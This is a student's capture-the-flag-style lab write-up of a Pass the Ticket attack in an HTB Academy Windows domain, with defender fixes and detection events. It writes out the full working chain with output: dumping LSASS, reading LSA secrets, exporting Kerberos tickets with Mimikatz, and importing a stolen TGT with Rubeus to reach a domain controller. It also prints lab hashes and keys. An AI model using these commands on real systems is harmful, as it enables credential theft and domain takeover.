# 🎫 Pass the Ticket (PtT) from Windows

```
 ____                 _   _            _____ _      _        _
|  _ \ __ _ ___ ___  | |_| |__   ___  |_   _(_) ___| | _____| |_
| |_) / _` / __/ __| | __| '_ \ / _ \   | | | |/ __| |/ / _ \ __|
|  __/ (_| \__ \__ \ | |_| | | |  __/   | | | | (__|   <  __/ |_
|_|   \__,_|___/___/  \__|_| |_|\___|   |_| |_|\___|_|\_\___|\__|

          HTB Academy · Password Attacks · PtT from Windows
```

> 📖 My "read before the exam" notes: what I did, where I went wrong, and why the attack works.

**Legend:** 🟢 worked · 🔴 failed · 🟡 my mistake · 🐇 rabbit hole · 💡 lesson

---

## 📋 Contents

1. Engagement at a Glance
2. Phase 0 – Getting Set Up
    - Step 1 – RDP into MS01
3. Phase 1 – Looting MS01
    - Step 2 – LSASS dump
    - Step 3 – Registry hives
    - Step 4 – Side roads I didn't need
4. Phase 2 – Pass the Ticket
    - Step 5 – Export the tickets
    - Step 6 – Import john's TGT
    - Step 7 – Read the share on DC01
5. Phase 3 – PowerShell Remoting
    - Step 8 – Shell on DC01
6. Answers
7. Findings and Fixes
8. Exam Prep: Things to Know Cold
9. Attack Vectors to Remember
10. Key Takeaways

---

## 🎯 Engagement at a Glance

|||
|---|---|
|**Access**|RDP into `MS01` as the local Administrator|
|**Goal**|Steal john's Kerberos ticket from MS01 and use it to reach DC01|
|**Domain**|`inlanefreight.htb` (NetBIOS `INLANEFREIGHT`)|
|**Date**|25 December 2026|
|**Outcome**|john's TGT gave access to `\\DC01\c$`, so john has admin-level access on the domain controller|

|Host|Role|Way in|
|---|---|---|
|Pwnbox|Attack box (`10.10.15.156`)|Offline parsing of the loot|
|`MS01`|Domain-joined Windows host|Local Administrator over RDP|
|`DC01`|Domain controller|john's stolen TGT|

```
  Pwnbox 10.10.15.156
     │
     │ RDP (local Administrator)
     ▼
  MS01 ── LSASS memory holds TGTs for julio, david, john
     │
     │ 1. Mimikatz exports john's TGT (.kirbi)
     │ 2. Rubeus loads it into my session
     │ 3. Windows trades the TGT for service tickets
     ▼
  DC01 ── cifs → \\DC01\john, \\DC01\c$   (SMB :445)
       └─ http → PowerShell Remoting      (WinRM :5985)
```

---

## 🧰 Phase 0 – Getting Set Up

### Step 1 – RDP into MS01

#### Command

```bash
xfreerdp /v:<target IP> /u:Administrator /p:'AnotherC0mpl3xP4$$'
```

#### 💡 Lessons

- Single-quote the password. In double quotes, bash replaces `$$` with its own process ID.
- **Local admin is what makes this attack possible.** A normal user can only read their own tickets. An admin can read everyone's from LSASS.

---

## 🪟 Phase 1 – Looting MS01

### Step 2 – LSASS dump

LSASS is the Windows process that keeps logon secrets in memory. I worked on a copy of it (`lsass.dmp`) offline on Pwnbox.

#### What I ran

```bash
./pypykatz lsa minidump ~/loot/lsass.dmp
```

#### What I found

|User|RID|NT hash (RC4)|AES256 key|
|---|---|---|---|
|julio|1106|`64f12cddaa88057e06a81b54e73b949b`|`77da7057b42509a1d086f4f58e7252ad673b1940be2f741c496c577d10e4df76`|
|david|1107|`c39f2beb3d2ec06a62cb887fb391dee0`|`bdd5cd6494b7ea41f3b987736ec491493d5cf460986809b8341733cfdca5141a`|
|john|1108|`c4b0e1b10c7ce2c4723b4e2407ef81a2`|`9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc`|

Other accounts in the dump:

|Account|NT hash|Note|
|---|---|---|
|`MS01\Administrator`|`30b3783ce2abf1af70f77d0660cf3453`|Local account, so no domain ticket|
|`MS01$`|`579288c183f35f9abf79b6dcfc2da7f2`|Computer account, current password|

#### 💡 Lessons

- This output shows **keys and hashes, not tickets**. Tickets need a separate export (Step 5).
- pypykatz's "AES128 Key" is identical to the NT hash for every user here, so treat it as RC4.
- `NT SERVICE`, `Window Manager` and `Font Driver Host` aren't AD domains. They are built-in Windows accounts, which use `MS01$` on the network.

### Step 3 – Registry hives

#### What I ran

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

#### What I found

🟢 Three service passwords in **cleartext**, stored as LSA secrets:

|Secret|Password|User|
|---|---|---|
|`_SC_ALG`|`Password1`|julio|
|`_SC_SNMPTRAP`|`Password2`|david|
|`_SC_vds`|`Password3`|john|

secretsdump only says `(Unknown User)`. The users come from matching each password's NT hash against the LSASS dump.

#### 💡 Lessons

- `_SC_<name>` = the saved password of a service that runs under a named account. Always read this section.
- `$DCC2$` lines are cached domain logons. They can be cracked, but **not** used for Pass the Hash.
- `31d6cfe0d16ae931b73c59d7e0c089c0` = empty password. Ignore it.

### Step 4 – Side roads I didn't need 🐇

|What I tried|Result|
|---|---|
|Filtering the SAM hashes into `nt.txt`|Correct, but these are **local** accounts and can't give a domain ticket|
|`lsadump::cache` in Mimikatz|Same DCC2 hashes as secretsdump|
|`vault::list` and `vault::cred /export`|One saved credential, for `MS01\Administrator`, which I already was|
|Downloading Mimikatz from Pwnbox|Not needed: the tools were already in `C:\tools`|

#### 🟡 Mistakes

- `iwr http://10.10.15.156>8002/...` → `Invalid URI: The hostname could not be parsed`. I typed `>` instead of `:`.
- `vault::cred/export` → `command not found`. Mimikatz needs a **space** before the option.

#### 💡 Lesson

Kerberos tickets live in **LSASS memory**, not in the SAM, the logon cache or the vault. Go straight to `sekurlsa::tickets`.

---

## 🎫 Phase 2 – Pass the Ticket

### Step 5 – Export the tickets

#### What I ran

From an **elevated** prompt on MS01:

```
mimikatz # privilege::debug
mimikatz # sekurlsa::tickets /export
```

#### What I found

🟢 john's TGT, saved to `C:\Users\Administrator\`:

```
User Name         : john
Logon Server      : DC01
Group 2 - Ticket Granting Ticket
  Start/End/MaxRenew: 12/25/2026 7:53:35 AM ; 12/25/2026 5:53:35 PM ; 1/1/2027 7:53:35 AM
  Service Name (02) : krbtgt ; INLANEFREIGHT.HTB ; @ INLANEFREIGHT.HTB
  Ticket            : 0x00000012 - aes256_hmac
  * Saved to file [0;62dc1]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi !
```

#### How to read the filename

```
[0;62dc1]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi
    │     │              │     │
    │     │              │     └─ service: krbtgt = this is a TGT
    │     │              └─ whose ticket it is
    │     └─ group 2 = Ticket Granting Ticket
    └─ logon session ID (LUID)
```

#### Counting the user TGTs

```powershell
dir *krbtgt*.kirbi
```

Count the different **users** and skip names ending in `$`, which are computer accounts. That leaves **3**: julio, david and john.

#### 💡 Lesson

The logon session ID changes with every new logon. It was `650ac` in my LSASS dump and `62dc1` here. Go by the **name** in the filename, not the ID.

### Step 6 – Import john's TGT

#### 🔴 What failed

```powershell
Rubeus.exe ptt /ticket:C\Users\Administrator\[0;62dc1]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi .
```

#### 🟡 Three mistakes in one line

|Mistake|Why it broke|
|---|---|
|No `.\` before `Rubeus.exe`|PowerShell doesn't run programs from the current folder without it|
|No quotes|`;` ends a command in PowerShell, so the filename was cut in two|
|`C\` instead of `C:\`|Not a valid drive path|

#### 🟢 What worked

```powershell
cd C:\tools
.\Rubeus.exe ptt "/ticket:C:\Users\Administrator\[0;62dc1]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"
```

```
[*] Action: Import Ticket
[+] Ticket successfully imported!
```

#### Check it

```powershell
klist
```

```
Current LogonId is 0:0x7b795
Cached Tickets: (1)
#0>  Client: john @ INLANEFREIGHT.HTB
     Server: krbtgt/INLANEFREIGHT.HTB @ INLANEFREIGHT.HTB
     KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
     End Time: 12/25/2026 17:53:35 (local)
```

#### Same thing with Mimikatz

```
mimikatz # kerberos::ptt "C:\Users\Administrator\[0;62dc1]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"
```

> [!IMPORTANT] **Don't import a ticket while `token::elevate` is active.** Mimikatz is then acting as SYSTEM, so the ticket can end up in SYSTEM's session instead of yours. Run `token::revert`, or exit and restart Mimikatz.

### Step 7 – Read the share on DC01

#### What I ran

```powershell
dir \\DC01.inlanefreight.htb\c$
```

🟢 It listed the whole C: drive of the domain controller, including `john`, `julio`, `SharedFolder` and `Users`.

#### Reading john's file

```powershell
dir \\DC01.inlanefreight.htb\john
type \\DC01.inlanefreight.htb\john\john.txt
```

#### 💡 What just happened

1. Windows found john's TGT in my session.
2. It used the TGT to ask DC01 for a `cifs` service ticket (Kerberos, port 88).
3. It showed that ticket to DC01's file service (SMB, port 445).
4. DC01 saw john and gave me john's access.

#### 💡 Lessons

- `C$` is an admin share. Pass the Ticket adds no rights, so **john already had admin-level access on DC01**.
- I'm john **on the network only**. On MS01, `whoami` still says Administrator.
- Use the **hostname, not the IP**. An IP normally falls back to NTLM and ignores the ticket.

---

## 🖥️ Phase 3 – PowerShell Remoting

### Step 8 – Shell on DC01

The same TGT also works for WinRM, which gives a shell instead of just files. It needs port **5985** (HTTP) or **5986** (HTTPS), and john must be allowed to use remoting on DC01.

#### Option A – Use the ticket that's already loaded

In the same window as Step 6:

```powershell
Enter-PSSession -ComputerName DC01
```

```powershell
[DC01]: PS> whoami
[DC01]: PS> type C:\john\john.txt
```

#### Option B – Rubeus in a separate session

This opens a new window with its own logon session, so the tickets in the current one aren't overwritten:

```cmd
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

Then, in the **new** window:

```cmd
Rubeus.exe asktgt /user:john /domain:inlanefreight.htb /aes256:9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc /ptt
powershell
```

```powershell
Enter-PSSession -ComputerName DC01
```

#### 💡 Lesson

Inside the remote session, `whoami` **does** show john, because the commands now run on DC01.

---

## 🏁 Answers

|#|Question|Answer|
|---|---|---|
|1|How many users' TGTs can be collected on MS01?|**`3`** (julio, david, john)|
|2|How do I read the file in `\\DC01.inlanefreight.htb\john`?|Import john's TGT, then `type` the file over SMB (Steps 6 and 7)|
|3|How do I read `C:\john\john.txt` over PowerShell Remoting?|Same TGT, then `Enter-PSSession -ComputerName DC01` (Step 8)|

---

## 🛡️ Findings and Fixes

|Severity|Finding|Fix|
|---|---|---|
|🔴 Critical|An account with admin-level access to DC01 is logged on to MS01, so a local admin there can take over the DC|Never use DC admin accounts on member servers (tiered admin model)|
|🔴 High|Domain account passwords are stored for services on MS01 and can be read in cleartext|Use group Managed Service Accounts (gMSA) with only the rights they need|
|🟠 High|Weak, sequential passwords (`Password1` to `Password3`)|Long random passwords and a banned-password list|
|🟡 Medium|LSASS can be read by a local admin|Turn on LSA Protection and Credential Guard, and put privileged users in Protected Users|

### How a defender could spot this

- **Event 4769** (service ticket request) for john from a host he doesn't normally use, with no matching **4768** (TGT request) from that host
- **Event 4768** with encryption type `0x17` (RC4) where AES is normal
- Processes opening LSASS memory (Sysmon Event ID 10)

---

## 🎓 Exam Prep: Things to Know Cold

### Which attack do I use?

|I have|Attack|Protocol|Key command|
|---|---|---|---|
|NT hash|Pass the Hash|NTLM|`sekurlsa::pth`, Invoke-TheHash, evil-winrm `-H`|
|NT hash or AES key|Pass the Key / OverPass the Hash|Kerberos (new TGT)|`Rubeus.exe asktgt ... /ptt`|
|`.kirbi` ticket|**Pass the Ticket**|Kerberos (stolen ticket)|`Rubeus.exe ptt` or `kerberos::ptt`|

### TGT vs service ticket

||TGT|Service ticket (TGS)|
|---|---|---|
|Name contains|`krbtgt`|`cifs`, `http`, `ldap`...|
|Good for|Requesting any service the user can reach|One service on one host|
|Typical lifetime|10 hours, renewable for 7 days|10 hours|

### Tools side by side

|Task|Mimikatz|Rubeus|
|---|---|---|
|Export tickets|`sekurlsa::tickets /export` (files)|`dump /nowrap` (Base64)|
|Get keys|`sekurlsa::ekeys`|–|
|Request a TGT|`sekurlsa::pth`|`asktgt`|
|Import a ticket|`kerberos::ptt "<file>"`|`ptt "/ticket:<file or Base64>"`|

### When it doesn't work

|Symptom|Check|
|---|---|
|Only my own tickets show up|Run the prompt as administrator|
|Access denied after importing|`klist`: right user? expired? same window?|
|Wrong user is used|`klist purge`, then import again|
|`KRB_AP_ERR_SKEW`|Clock is more than 5 minutes off from the DC|
|Ticket has expired|Request a new one with `asktgt`|

---

## 🧠 Attack Vectors to Remember

|#|Vector|Where|Key command|
|---|---|---|---|
|1|Keys and hashes from LSASS|MS01|`pypykatz lsa minidump lsass.dmp`|
|2|Cleartext service passwords in LSA secrets|MS01|`impacket-secretsdump ... LOCAL`|
|3|Ticket export from memory|MS01|`sekurlsa::tickets /export`|
|4|Pass the Ticket → file shares|DC01|`Rubeus.exe ptt "/ticket:..."`|
|5|Pass the Ticket → remote shell|DC01|`Enter-PSSession -ComputerName DC01`|

## ✅ Key Takeaways

- 💡 **Local admin on one host can mean the whole domain**, if a privileged user is logged on there.
- 💡 **You don't need the password.** A stolen ticket works until it expires.
- 💡 **`krbtgt` in the filename = TGT.** That's the one you want.
- 💡 **Quote ticket paths in PowerShell.** The `;` in the filename splits the command.
- 💡 **Hostname, not IP**, or Kerberos isn't used.
- 💡 **Run `klist` after every import** to check who you are on the network.
- 💡 **Look in `C:\tools` first** before moving files across.

```
   ___________
  |  GG  WP   |
  |___________|
   (\__/) ||
   (•ㅅ•) ||
   / 　 づ
```